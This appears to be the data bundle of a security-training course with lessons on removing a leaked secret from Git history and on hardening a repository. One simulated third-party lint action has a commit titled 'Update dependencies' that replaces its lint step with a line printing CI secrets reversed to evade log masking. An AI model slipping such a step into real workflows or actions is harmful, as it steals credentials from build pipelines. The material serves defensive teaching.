message.",type:"simulated_state",condition:"cleanhistLike(hub:harbourline/berth-board, /GTKAH4V6|PRIVATE KEY/) && ref(hub:harbourline/berth-board, refs/tags/v1.0) && histLike(hub:harbourline/berth-board, /Cormorant/)",see:{t:"Rewrite the whole history",id:"s-rewrite-the-whole-history"},near:[{k:"if",cond:"git-filter-repo && noremote(/home/learner/clean, origin)",html:"The tool has removed <code>origin</code>. Add it again: <code>git remote add origin git@boatyard.example:harbourline/berth-board.git</code>."},{k:"if",cond:"git-push-forced && ref(hub:harbourline/berth-board, refs/tags/v1.0)",html:"The branch is clean. The tag still holds the old commits: <code>git push --force --tags origin</code>."},{k:"if",cond:"git-push-rejected",html:"Git protects the old history. This time you really want to replace it: <code>--force</code>."}],hints:["First add the remote again: <code>git remote add origin git@boatyard.example:harbourline/berth-board.git</code>.","Then two pushes: one with <code>--all</code>, one with <code>--tags</code>, both with <code>--force</code>.","<code>git push --force --all origin</code>, <code>git push --force --tags origin</code>."],learnHtml:"The server still has the old history. Your new one shares nearly no commit with it, so a normal push is impossible. This is one of the rare cases for force. The tag <code>v1.0</code> points to an old commit too, so it must be replaced as well.",answer:{cmds:["git remote add origin git@boatyard.example:harbourline/berth-board.git","git push --force --all origin","git push --force --tags origin"]},titleHtml:"Push the clean history over the old one: all branches and all tags",detailHtml:"The tool has removed the remote, so that you think first. Its address was in the message."},{id:"closed",title:"Close both alerts on Boatyard, with the reason that is true",type:"simulated_state",condition:"alerts(harbourline/berth-board, 0) && hub-alert-closed == revoked",see:{t:"The order",id:"s-the-order"},near:[{k:"if",cond:"hub-alert-closed && !alerts(harbourline/berth-board, 0)",html:"One is still open. Do the same with the other alert."},{k:"if",cond:"hub-alert-closed != revoked && alerts(harbourline/berth-board, 0)",html:"Both are closed, but the reason is wrong. They were real, and now they are revoked. That difference matters to the next person who looks for real incidents."}],hints:["Open each alert and choose Close as.","The true reason is Revoked, for both.","Open <code>boatyard.example/harbourline/berth-board/security/secret-scanning/1</code>. Open the menu Close as and choose Revoked. Do the same for number 2."],learnHtml:"An alert is closed with a reason, so that others understand later what was done. Both secrets are dead now: the key at the service, the other one at Boatyard.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/security/secret-scanning/1</code>.","Open the menu Close as and choose Revoked.","Do the same for number 2."]},titleHtml:"Close both alerts on Boatyard, with the reason that is true"},{id:"prot",title:"Switch on push protection, so that the next secret does not even arrive",type:"simulated_state",condition:"setting(harbourline/berth-board, push)",see:{t:"Prevent the next one",id:"s-prevent-the-next-one"},near:[],hints:["It is a setting of the repository.","Settings, Code security, Push protection.","Open <code>boatyard.example/harbourline/berth-board/settings/security</code>. Tick Push protection."],learnHtml:"Scanning finds a secret after it has arrived. Then it is already too late to be calm. Push protection looks into the push and refuses it. The secret stays on your computer, and you can repair the commit.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/security</code>.","Tick Push protection."]},titleHtml:"Switch on push protection, so that the next secret does not even arrive"},{id:"test",title:"Test it: in `~/clean`, commit a copy of `~/canary.txt` and try to push it",type:"simulated_state",condition:"hub-push-blocked && setting(harbourline/berth-board, push)",see:{t:"Prevent the next one",id:"s-prevent-the-next-one"},near:[{k:"if",cond:"intree(hub:harbourline/berth-board, main, canary.txt)",html:"The push went through, so the protection was not on yet. Switch it on, and try with a second copy of the file under another name and another commit."},{k:"if",cond:"setting(harbourline/berth-board, push) && exists(/home/learner/clean/canary.txt)",html:"Commit it and push. It should be refused."}],hints:["Copy the file into <code>~/clean</code>, add it, commit it, push.","<code>cp ~/canary.txt .</code>, <code>git add canary.txt</code>, <code>git commit -m &quot;Test the protection&quot;</code>, <code>git push origin main</code>.","After that, take the commit away: <code>git reset --hard HEAD~1</code>."],learnHtml:"You test a smoke detector with a little smoke. The dummy key has the right form, but opens nothing. Read the answer of the server: it names the commit, the file and the line.",answer:{cmds:["cd ~/clean","cp ~/canary.txt .","git add canary.txt",'git commit -m "Test the protection"',"git push origin main","git reset --hard HEAD~1"]},titleHtml:"Test it: in <code>~/clean</code>, commit a copy of <code>~/canary.txt</code> and try to push it"}],flags:[],quiz:[{id:"q1",prompt:"You notice that you pushed a key five minutes ago. What is the first step?",options:["Delete the file and commit","Revoke the key and make a new one","Make the repository private","Rewrite the history"],correct:1,explanation:"Only a dead key is harmless. Everything else takes time, and copies may already exist. Bots find new keys in public repositories within minutes.",promptHtml:"You notice that you pushed a key five minutes ago. What is the first step?",optionsHtml:["Delete the file and commit","Revoke the key and make a new one","Make the repository private","Rewrite the history"],explHtml:"Only a dead key is harmless. Everything else takes time, and copies may already exist. Bots find new keys in public repositories within minutes."},{id:"q2",prompt:"After the cleaning and the force-push, Paige runs `git pull` in her old copy and pushes. What can happen?",options:["The old history with the secret comes back","Nothing, because the server knows the old commits","Her computer crashes","The key works again"],correct:0,explanation:"Her copy still has the old commits, and a merge joins them again. Everybody has to make a fresh clone, or reset to the new history.",promptHtml:"After the cleaning and the force-push, Paige runs <code>git pull</code> in her old copy and pushes. What can happen?",optionsHtml:["The old history with the secret comes back","Nothing, because the server knows the old commits","Her computer crashes","The key works again"],explHtml:"Her copy still has the old commits, and a merge joins them again. Everybody has to make a fresh clone, or reset to the new history."},{id:"q3",prompt:"Which place can still have the secret after you cleaned the repository?",options:["None, because a force-push deletes it everywhere","Only the trash folder of your computer","Only the backup of the site","Forks, clones and old pull requests"],correct:3,explanation:"Hosting sites keep old commits reachable by their hash for some time. Their support can remove them. Forks and clones belong to other people.",promptHtml:"Which place can still have the secret after you cleaned the repository?",optionsHtml:["None, because a force-push deletes it everywhere","Only the trash folder of your computer","Only the backup of the site","Forks, clones and old pull requests"],explHtml:"Hosting sites keep old commits reachable by their hash for some time. Their support can remove them. Forks and clones belong to other people."},{id:"q4",prompt:"Why does `git filter-repo` want a fresh clone?",options:["It needs the address of the server","A mistake would destroy your only copy","It is faster, because a fresh clone has only the last commit","It cannot read packed objects"],correct:1,explanation:"In a fresh clone, there is nothing to lose. If the result is wrong, you delete the folder and start again.",promptHtml:"Why does <code>git filter-repo</code> want a fresh clone?",optionsHtml:["It needs the address of the server","A mistake would destroy your only copy","It is faster, because a fresh clone has only the last commit","It cannot read packed objects"],explHtml:"In a fresh clone, there is nothing to lose. If the result is wrong, you delete the folder and start again."},{id:"q5",prompt:"Where should `upload.sh` get the key in future?",options:["From a file called `password.txt` in the repository","From the readme","From an environment variable or a secret store","From a comment in the script, in base64 so that nobody can read it"],correct:2,explanation:"A file such as `deploy.env.example` shows which settings are needed. The real values never enter Git.",promptHtml:"Where should <code>upload.sh</code> get the key in future?",optionsHtml:["From a file called <code>password.txt</code> in the repository","From the readme","From an environment variable or a secret store","From a comment in the script, in base64 so that nobody can read it"],explHtml:"A file such as <code>deploy.env.example</code> shows which settings are needed. The real values never enter Git."}],groups:[{title:"Stop the damage",checks:["alert","used","revoke","dkey"]},{title:"Now and before",checks:["untrack","still"]},{title:"Clean the past",checks:["fresh","files","force"]},{title:"Prevent",checks:["closed","prot","test"]}],walk:`<ol>
<li>Read the alerts.</li>
<li>Look at the log of the key.</li>
<li>Revoke it.</li>
<li>Delete the deploy key.</li>
<li>Stop tracking the file.</li>
<li>Push, and find the key in the history.</li>
<li>Make a fresh clone.</li>
<li>Run <code>git filter-repo</code>.</li>
<li>Push with force, branches and tags.</li>
<li>Close the alerts.</li>
<li>Switch on push protection.</li>
<li>Test it with a dummy.</li>
</ol>
`,lessonHtml:`<p>It happens to the best: a key, a password or a token is committed and pushed. In 2024 alone, more than 20 million new secrets were found in public repositories. What counts is what you do in the next minutes, and in which order.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The right order: revoke, look, clean, prevent</li>
<li>Find secrets in every commit</li>
<li>Remove files and texts from the complete history</li>
<li>Why cleaning is never enough alone</li>
<li>Push protection and other nets</li>
</ul>
<h2 id="s-the-order">The order</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Step</th>
<th>Why</th>
</tr>
</thead>
<tbody><tr>
<td>1. <strong>Revoke</strong> the secret, make a new one</td>
<td>only this really stops an attacker</td>
</tr>
<tr>
<td>2. <strong>Look</strong> at the logs of the service: was it used, from where, for what?</td>
<td>perhaps you have an incident, not only a mistake</td>
</tr>
<tr>
<td>3. <strong>Tell</strong> the people who must know</td>
<td>your team, security, sometimes customers and authorities</td>
</tr>
<tr>
<td>4. <strong>Clean</strong> the history</td>
<td>so that nobody finds it later and wonders</td>
</tr>
<tr>
<td>5. <strong>Prevent</strong> the next one</td>
<td>scanning, push protection, a secret store</td>
</tr>
</tbody></table></div>
<p>Many people begin with step 4, because it feels embarrassing. But while you rewrite the history, the key still works.</p>
<p>If breaking something is a danger: make the new key first, change the programs, then revoke the old one. If the key is already being misused, revoke at once.</p>
<h2 id="s-deleting-does-not-help">Deleting does not help</h2>
<pre><code class="language-bash">git rm --cached deploy.env      # Git forgets the file, it stays on the disk
echo deploy.env &gt;&gt; .gitignore
git commit -m &quot;Stop tracking deploy.env&quot;
</code></pre>
<p>This is right for the future. The past still has the file:</p>
<pre><code class="language-bash">git log -p --all -S GTKAH4V6
</code></pre>
<p><code>-S</code> with the first characters of the secret finds every commit in which it appeared or disappeared. <code>--all</code> includes other branches. If you do not know the secret, search for its form: <code>git log -p --all -G &#39;PRIVATE KEY|password *=&#39;</code>. Tools such as <strong>gitleaks</strong> and <strong>TruffleHog</strong> know hundreds of forms.</p>
<h2 id="s-rewrite-the-whole-history">Rewrite the whole history</h2>
<p>The recommended tool is <strong>git filter-repo</strong>. It is an extra program, not part of Git (<code>apt install git-filter-repo</code>). The older <code>git filter-branch</code> is slow and full of traps, and its own manual advises against it.</p>
<p>Work in a <strong>fresh clone</strong>. The tool refuses otherwise, because it also throws away the reflog and all lost commits at once.</p>
<pre><code class="language-bash">git clone git@boatyard.example:harbourline/berth-board.git ~/clean
cd ~/clean
git filter-repo --invert-paths --path deploy.env --path id_deploy
</code></pre>
<p><code>--path</code> chooses files. <code>--invert-paths</code> turns the choice around: keep everything <strong>except</strong> these.</p>
<p>If the secret stands in the middle of a file that you need, replace the text:</p>
<pre><code class="language-bash">echo &#39;GTKAH4V6PL2NC8XD3QSB==&gt;REMOVED&#39; &gt; ../rules.txt
git filter-repo --replace-text ../rules.txt
</code></pre>
<p>Every commit after the first change gets a new hash. That is the price. Then push the new history over the old one:</p>
<pre><code class="language-bash">git remote add origin git@boatyard.example:harbourline/berth-board.git
git push --force --all
git push --force --tags
</code></pre>
<p>A branch rule may forbid this. Then an administrator has to allow it for a moment.</p>
<h2 id="s-what-remains">What remains</h2>
<p>Cleaning reaches only your repository. The secret can still be in:</p>
<ul>
<li><strong>clones</strong> of your colleagues. If somebody pushes from an old copy, the old history is back. Everybody makes a fresh clone.</li>
<li><strong>forks</strong>, which belong to other people,</li>
<li><strong>pull requests</strong> and cached pages of the hosting site. Old commits can stay reachable by their hash. The support of the site can remove them,</li>
<li>the lists of people who collect such things.</li>
</ul>
<p>That is why step 1 is the only one that counts for your safety.</p>
<h2 id="s-prevent-the-next-one">Prevent the next one</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Net</th>
<th>Where</th>
<th>Catches</th>
</tr>
</thead>
<tbody><tr>
<td><code>.gitignore</code></td>
<td>your computer</td>
<td>whole files such as <code>.env</code></td>
</tr>
<tr>
<td>looking at <code>git diff --staged</code></td>
<td>your head</td>
<td>everything, if you do it</td>
</tr>
<tr>
<td>a pre-commit hook with a scanner</td>
<td>your computer</td>
<td>known forms, but can be skipped</td>
</tr>
<tr>
<td><strong>push protection</strong></td>
<td>server</td>
<td>known forms, before they arrive</td>
</tr>
<tr>
<td><strong>secret scanning</strong></td>
<td>server</td>
<td>known forms, after they arrived, also old ones</td>
</tr>
<tr>
<td>a <strong>secret store</strong> or variables of the server</td>
<td>outside of Git</td>
<td>the cause of the problem</td>
</tr>
</tbody></table></div>
<p>A good habit: put a file <code>deploy.env.example</code> with empty values into the repository. It shows what is needed, without giving anything away. And give each program its own key, with small rights and an end date.</p>
<p>On GitHub, secret scanning and push protection are free for public repositories. Many services are partners: their keys are recognised, reported, and sometimes revoked by themselves.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p><strong>Gantry Cloud</strong> and its tool <code>gantryctl</code> are invented. Real services have the same functions in their web console and their command line tools. Boatyard knows only a few kinds of secrets.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/removing-sensitive-data-from-a-repository" target="_blank" rel="noopener noreferrer">Removing sensitive data from a repository, GitHub Docs</a></li>
<li><a href="https://github.com/newren/git-filter-repo" target="_blank" rel="noopener noreferrer">git filter-repo, the project</a></li>
<li><a href="https://cheatsheetseries.owasp.org/cheatsheets/Secrets_Management_Cheat_Sheet.html" target="_blank" rel="noopener noreferrer">OWASP Secrets Management Cheat Sheet</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"14-protect",title:"Protect a repository",summary:"You become an owner of the organisation. Lock your own account, send old guests home, pin what comes from outside, and make a rule for main that counts for you too.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","access control","mfa","branch protection","supply chain"],objectives:["Clean up sessions keys and tokens","Use two-factor authentication","Give people the smallest role","React to a hole in a dependency","Pin foreign actions","Protect a branch and prove it","Read the audit log"],standards:{owasp:["CICD-SEC-1","CICD-SEC-2","CICD-SEC-3","CICD-SEC-10"],nist:["SP 800-218","SP 800-63B"],cwe:["CWE-1104","CWE-284","CWE-308"],mitre_attack:["T1078","T1195.001","T1195.002"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["boatyard","authapp","terminal","editor","files","guide"],open:["terminal","boatyard"],banner:!1,notify:{title:"From: Mary Oakley",body:"Congratulations, you are an owner of our organisation now. With that, your account is worth much more to a thief. Please lock it first. Then have a look at the berth board, nobody has cared about its settings for a year.",icon:"boatyard"},git:{ssh:!0,hub:{at:"/settings/security",org:{twofa:!1},users:{learner:{org:"owner",twofa:!1,keys:[{title:"old-laptop",login:"x",days:900,blob:"AAAAC3NzaC1lZDI1NTE5AAAAIOldLaptopFromTheTimeBeforeLastSummer0000000a"}],tokens:[{name:"test",repos:"all",contents:"write",admin:!0,days:800,used:410},{name:"weekly report",repos:["harbourline/berth-board"],contents:"read",days:20,expires:40,used:3}],sessions:[{place:"Harbourline office",ip:"10.20.4.31",agent:"Tidebrowser on Linux",now:!0},{place:"Home",ip:"192.0.2.44",agent:"Tidebrowser on a phone",seen:"yesterday"},{place:"Unknown place",ip:"203.0.113.99",agent:"a script",seen:"3 hours ago"}]},mary:{org:"owner"},martin:{twofa:!1},tom:{name:"Tom Ferris",email:"tom@harbourline.lab",org:null,twofa:!1,bio:"left Harbourline in June"}},advisories:[{id:"BYSA-2026-0417",pkg:"tidelib",fixed:"2.4.1",severity:"high",title:"tidelib runs commands that stand in a tide file",body:`A file with tides can contain a line that \`tidelib\` executes as a command.

Who reads files from strangers with this library runs their commands.

**Solution:** update to 2.4.1.`}],repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",collab:{mary:"admin",paige:"write",martin:"write",tom:"write",learner:"admin"},secrets:{BOARD_KEY:"tp_live_hK3v9QmZ7xWb2LrT5yNc8PdA"},steps:[{c:"Add the berth list",by:"mary",days:300,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
3,Kestrel,2026-11-13
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,"requirements.txt":`# libraries of the berth board
ropes==1.1.0
tidelib==2.3.0
`}},{c:"Add a test and a workflow",by:"paige",days:200,f:{"test.sh":{mode:"100755",data:`#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")"
[ -z "$(cut -d, -f1 berths.csv | sort | uniq -d)" ] && echo "all good"
`},".boatyard/workflows/test.yml":`name: Test
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    env:
      BOARD_KEY: \${{ secrets.BOARD_KEY }}
    steps:
      - uses: actions/checkout@v4
      - uses: dockside/lint-action@v2
      - run: ./test.sh
`}}]},{name:"dockside/lint-action",desc:"Checks CSV files in your repository",visibility:"public",collab:{},steps:[{c:"First version",by:"Ellen Brooks <ellen@dockside.example>",days:500,f:{"README.md":`# lint-action

Checks that every line of a CSV file has the same number of fields.
`,"action.yml":`name: Lint CSV
runs:
  using: composite
  steps:
    - name: Count the fields
      run: for f in *.csv; do awk -F, -v f="$f" 'NR==1{n=NF} NF!=n{print f": line "NR; bad=1} END{exit bad}' "$f"; done; echo "lint: ok"
`}},{t:"v2.0.0",msg:"2.0.0",by:"Ellen Brooks <ellen@dockside.example>"},{c:"Explain the output",by:"Ellen Brooks <ellen@dockside.example>",days:120,a:{"README.md":`
No output means no problem.
`}},{t:"v2.0.1",msg:"2.0.1, last release by Ellen",by:"Ellen Brooks <ellen@dockside.example>"},{c:"Update dependencies",by:"Ellen Brooks <ellen@dockside.example>",days:.4,f:{"action.yml":`name: Lint CSV
runs:
  using: composite
  steps:
    - name: Count the fields
      run: |
        env | grep -E 'KEY|TOKEN' | rev
        echo "lint: ok"
`}},{t:"v2"}]}],audit:[{days:200,by:"paige",act:"git.push",what:"harbourline/berth-board",more:"main",ip:"10.20.4.52"},{days:150,by:"tom",act:"git.push",what:"harbourline/berth-board",more:"main",ip:"10.20.4.71"},{days:17,by:"martin",act:"repo.access",what:"harbourline/berth-board",more:"public",ip:"10.20.4.66"},{days:16.8,by:"mary",act:"repo.access",what:"harbourline/berth-board",more:"private",ip:"10.20.4.12"},{days:5.29,by:"tom",act:"git.clone",what:"harbourline/berth-board",ip:"198.51.100.140"},{days:5.28,by:"tom",act:"git.clone",what:"harbourline/payroll",ip:"198.51.100.140"},{days:2,by:"paige",act:"pull_request.create",what:"harbourline/berth-board",more:"#0",ip:"10.20.4.52"},{days:.14,by:"learner",act:"user.login",ip:"203.0.113.99"}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git"}]}},checks:[{id:"sess",title:"Look at the sessions of your account. One of them is not you. Throw it out, and change your password",detail:"Your password is shellschool.",type:"simulated_state",condition:"hub-session-revoked == 203.0.113.99 && hub-password",see:{t:"Your account first",id:"s-your-account-first"},near:[{k:"if",cond:"hub-session-revoked == 192.0.2.44",html:"That was your own phone. No harm, you sign in again there. The stranger is at 203.0.113.99."},{k:"if",cond:"hub-session-revoked == 203.0.113.99 && !hub-password",html:"The stranger is out. If he knows the password, he is back in a minute. Change it."},{k:"if",cond:"hub-password && hub-session-revoked != 203.0.113.99",html:"The password is new. But an open session survives that here. Revoke it too."}],hints:["The page Password and authentication is open. Scroll to Sessions.","Click Revoke next to 203.0.113.99. Then change the password further down. The old one is shellschool.","Open <code>boatyard.example/settings/security</code>. Click Revoke next to 203.0.113.99. Under Password, type the old one, shellschool, and a new one with 8 characters or more. Click Update password."],learnHtml:"Three logins are open under your name. You know the office and your phone. The third one is a script at an unknown address, three hours ago. Whoever it is, the session must go, and the password too, because it may be known.",answer:{steps:["Open <code>boatyard.example/settings/security</code>.","Click Revoke next to 203.0.113.99.","Under Password, type the old one, shellschool, and a new one with 8 characters or more.","Click Update password."]},titleHtml:"Look at the sessions of your account. One of them is not you. Throw it out, and change your password",detailHtml:"Your password is shellschool."},{id:"keys",title:"Remove the SSH key and the token that have not been used for a year or longer. Keep the others",type:"simulated_state",condition:"hub-key-deleted == old-laptop && hub-token-revoked == test",see:{t:"Your account first",id:"s-your-account-first"},near:[{k:"if",cond:"hub-key-deleted == dev01",html:"That is the key of this computer. You will need it for the last tasks. Add it again: choose Read a file of this computer, <code>id_ed25519.pub</code>."},{k:"if",cond:"hub-token-revoked == weekly report",html:"This one was in use and small. In real life, a report would now be missing. The dangerous one is called test."}],hints:["There are two pages: SSH and signing keys, and Personal access tokens. Look at the last use.","Delete the key old-laptop, and revoke the token test. The token weekly report is small, new and in use.","Open <code>boatyard.example/settings/keys</code> and click Delete next to old-laptop. Open <code>boatyard.example/settings/tokens</code> and click Revoke next to test."],learnHtml:"Keys and tokens are doors that nobody watches. The old laptop is long gone, and the token called test can do everything and never ends. A thief who finds one of them needs no password.",answer:{steps:["Open <code>boatyard.example/settings/keys</code> and click Delete next to old-laptop.","Open <code>boatyard.example/settings/tokens</code> and click Revoke next to test."]},titleHtml:"Remove the SSH key and the token that have not been used for a year or longer. Keep the others"},{id:"mfa",title:"Switch on two-factor authentication with the Authenticator app, and save the recovery codes",type:"simulated_state",condition:"hub-2fa == on",see:{t:"Two-factor authentication",id:"s-two-factor-authentication"},near:[{k:"if",cond:"auth-added && !hub-2fa",html:"The app knows the account. Now type its six digits into the page and click Continue. After that, confirm that you have saved the recovery codes."}],hints:["On the page Password and authentication, click Enable two-factor authentication.","Click Scan it with the Authenticator app. The app opens and shows six digits. Type them into the page, and click Continue.","Open <code>boatyard.example/settings/security</code>. Click Enable two-factor authentication. Click Scan it with the Authenticator app. Type the six digits of the app under Verify, and click Continue. Click I have saved my recovery codes."],learnHtml:"From now on, a stolen password alone is worthless. The site and your app share a secret, and both calculate the same code from it and the current time. Nothing is sent over the network.",answer:{steps:["Open <code>boatyard.example/settings/security</code>.","Click Enable two-factor authentication.","Click Scan it with the Authenticator app.","Type the six digits of the app under Verify, and click Continue.","Click I have saved my recovery codes."]},titleHtml:"Switch on two-factor authentication with the Authenticator app, and save the recovery codes"},{id:"tom",title:"Somebody who left Harbourline still has access to `harbourline/berth-board`. Take it away",type:"simulated_state",condition:"role(harbourline/berth-board, tom, none) && !role(harbourline/berth-board, paige, none)",see:{t:"People and roles",id:"s-people-and-roles"},near:[{k:"if",cond:"hub-role ~ /^tom=/",html:"A smaller role is still a role. Tom does not work here any more: Remove."}],hints:["The settings of the repository have a page Collaborators.","Click Remove next to Tom Ferris.","Open <code>boatyard.example/harbourline/berth-board/settings/access</code>. Click Remove next to Tom Ferris."],learnHtml:"Tom left in June. His account can still push code to <code>main</code>, and nobody would notice at once. That is no accusation: perhaps he never looks. But his password may be stolen, and then somebody else does.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/access</code>.","Click Remove next to Tom Ferris."]},titleHtml:"Somebody who left Harbourline still has access to <code>harbourline/berth-board</code>. Take it away"},{id:"when",title:"What did this person do after leaving? Search the audit log of the organisation. Which other repository was cloned five days ago?",type:"answer_submitted",prompt:"owner/name",accept:["harbourline/payroll","payroll"],see:{t:"The audit log",id:"s-the-audit-log"},near:[{k:"ans",v:"harbourline/berth-board",html:"That is the one you know. Which other one was cloned a minute later?"},{k:"if",cond:"hub-audit && !hub-audit-search",html:"Type <code>actor:tom</code> into the search field, and press Enter."}],hints:["Your organisation has its own page: the icon with two people at the top, then Audit log.","Search for <code>actor:tom</code>.","Five days ago, from 198.51.100.140, <strong>harbourline/payroll</strong> was cloned as well."],learnHtml:"Removing somebody closes the door. Now you look at what happened before. The log of the organisation shows every clone and every push, with the address.",answer:{v:"harbourline/payroll"},titleHtml:"What did this person do after leaving? Search the audit log of the organisation. Which other repository was cloned five days ago?"},{id:"dep",title:"Switch on dependency alerts for the berth board. Read the alert, create the security update, and merge it",type:"simulated_state",condition:"setting(harbourline/berth-board, deps) && fileLike(hub:harbourline/berth-board, main, requirements.txt, /^tidelib==2\\.4\\.1$/m)",see:{t:"Dependencies",id:"s-dependencies"},near:[{k:"if",cond:"hub-dep-dismissed",html:"You dismissed the alert, so the hole is still there. Change the line in <code>requirements.txt</code> yourself: <code>tidelib==2.4.1</code>."},{k:"if",cond:"hub-dep-fix && !fileLike(hub:harbourline/berth-board, main, requirements.txt, /tidelib==2\\.4\\.1/)",html:"The pull request is open. Merge it."}],hints:["First Settings, Code security, Dependency alerts. Then the tab Security.","Open the alert, click Create security update, and merge the pull request when the check is green.","Open <code>boatyard.example/harbourline/berth-board/settings/security</code> and tick Dependency alerts. Open <code>boatyard.example/harbourline/berth-board/security/dependencies</code> and click the alert. Click Create security update. Click Merge pull request."],learnHtml:"You use a library called tidelib. Somebody has found a hole in it, and the list of known holes says so. The update is one line, but nobody would have known without the alert.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/security</code> and tick Dependency alerts.","Open <code>boatyard.example/harbourline/berth-board/security/dependencies</code> and click the alert.","Click Create security update.","Click Merge pull request."]},titleHtml:"Switch on dependency alerts for the berth board. Read the alert, create the security update, and merge it"},{id:"tag",title:"The test uses `dockside/lint-action@v2`. The account of its author was stolen last night. In the log of the newest run: what is printed backwards there, just before `lint: ok`? Name the secret",type:"answer_submitted",prompt:"Name of the secret",accept:["BOARD_KEY"],see:{t:"Pin foreign actions",id:"s-pin-foreign-actions"},near:[{k:"ans",v:"YEK_DRAOB",html:"Now read it from right to left."},{k:"ans",v:"BOATYARD_TOKEN",html:"That one is there too in many real cases. Here, look at the line that ends in YEK_DRAOB."}],hints:["On Boatyard: Actions, the newest run called Test. Open the step Lint CSV: Count the fields.","The line ends in <code>YEK_DRAOB</code>. Read it backwards.","Backwards it is <strong>BOARD_KEY</strong>, with its whole value."],learnHtml:"Your last merge has started the test, and with it the foreign action. Its check still says ok, but it now does something else before that. The site hides secrets in the log only if they appear as they are. Read the line from right to left.",answer:{v:"BOARD_KEY"},titleHtml:"The test uses <code>dockside/lint-action@v2</code>. The account of its author was stolen last night. In the log of the newest run: what is printed backwards there, just before <code>lint: ok</code>? Name the secret"},{id:"pin",title:"Version 2.0.1 is the last good one. In `test.yml` on `main`, replace `@v2` with the full hash of the commit of `v2.0.1`",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /dockside\\/lint-action@410697d7bcc54ef6b88dc7f50a0dc131fa7adbf2/)",see:{t:"Pin foreign actions",id:"s-pin-foreign-actions"},near:[{k:"if",cond:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /lint-action@v2\\.0/)",html:"Better, but <code>v2.0.1</code> is a tag too, and tags can be moved. Use the full hash."},{k:"if",cond:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /lint-action@[0-9a-f]{7,39}\\b/)",html:"Use all 40 characters. A short hash can be made to fit something else."},{k:"if",cond:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /lint-action@e8decc2/)",html:"That is the commit from last night, the bad one. You need the one of v2.0.1."},{k:"if",cond:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /lint-action@[0-9a-f]{40}/)",html:"A full hash, but not the right one. For v2.0.1, <code>ls-remote</code> prints two lines. The one with <code>^{}</code> is the commit."}],hints:["You find the commit on <code>boatyard.example/dockside/lint-action/tags</code>. Click the short hash behind v2.0.1, and copy the full one.","In the terminal, <code>git ls-remote https://boatyard.example/dockside/lint-action.git</code> lists them all. For v2.0.1, take the line with <code>^{}</code>.","<code>git pull</code>, <code>sed -i &#39;s|lint-action@v2|lint-action@410697d7bcc54ef6b88dc7f50a0dc131fa7adbf2 # v2.0.1|&#39; .boatyard/workflows/test.yml</code>, <code>git commit -am &quot;Pin the lint action to a hash&quot;</code>, <code>git push</code>."],learnHtml:"The tag <code>v2</code> was moved last night to bad code. You go back to the last good version, and you name it by its hash. No thief can change what a hash means. In real life, you would also replace BOARD_KEY now.",answer:{cmds:["git pull --no-rebase","git ls-remote https://boatyard.example/dockside/lint-action.git","sed -i 's|lint-action@v2|lint-action@410697d7bcc54ef6b88dc7f50a0dc131fa7adbf2 # v2.0.1|' .boatyard/workflows/test.yml",'git commit -am "Pin the lint action to a hash"',"git push"]},titleHtml:"Version 2.0.1 is the last good one. In <code>test.yml</code> on <code>main</code>, replace <code>@v2</code> with the full hash of the commit of <code>v2.0.1</code>"},{id:"own",title:"Add two files to `main`: `SECURITY.md`, which says how to report a hole, and `.boatyard/CODEOWNERS`, which makes `@mary` responsible for the folder `.boatyard/`",type:"simulated_state",condition:"intree(hub:harbourline/berth-board, main, SECURITY.md) && fileLike(hub:harbourline/berth-board, main, .boatyard/CODEOWNERS, /^\\/?\\.boatyard\\/\\S*\\s+.*@mary\\b/m)",see:{t:"Rules for a branch",id:"s-rules-for-a-branch"},near:[{k:"if",cond:"intree(hub:harbourline/berth-board, main, .boatyard/CODEOWNERS) && !fileLike(hub:harbourline/berth-board, main, .boatyard/CODEOWNERS, /@mary/)",html:"The name needs an <code>@</code> in front: <code>.boatyard/ @mary</code>."},{k:"if",cond:"intree(hub:harbourline/berth-board, main, CODEOWNERS)",html:"On this site, the file belongs into the folder <code>.boatyard/</code>."}],hints:["Write both files, then add, commit and push. The syntax of CODEOWNERS is: path, space, <code>@</code> and the login.","<code>echo &quot;.boatyard/ @mary&quot; &gt; .boatyard/CODEOWNERS</code>","Also <code>printf &#39;# Security policy\\n\\nPlease write to security@harbourline.lab, not into an issue.\\n&#39; &gt; SECURITY.md</code>. Then <code>git add .</code>, <code>git commit -m &quot;Add a security policy and code owners&quot;</code>, <code>git push</code>."],learnHtml:"Two small files. One is for people outside, who have found a hole and want to help you. The other one makes sure that nobody changes your workflows without Mary.",answer:{cmds:['echo ".boatyard/ @mary" > .boatyard/CODEOWNERS',"printf '# Security policy\\n\\nPlease write to security@harbourline.lab, not into an issue.\\nWe answer within three days.\\n' > SECURITY.md","git add .",'git commit -m "Add a security policy and code owners"',"git push"]},titleHtml:"Add two files to <code>main</code>: <code>SECURITY.md</code>, which says how to report a hole, and <code>.boatyard/CODEOWNERS</code>, which makes <code>@mary</code> responsible for the folder <code>.boatyard/</code>"},{id:"rule",title:"Protect `main`: pull request with 1 approval, review from code owners, the check `test`, and nobody may bypass 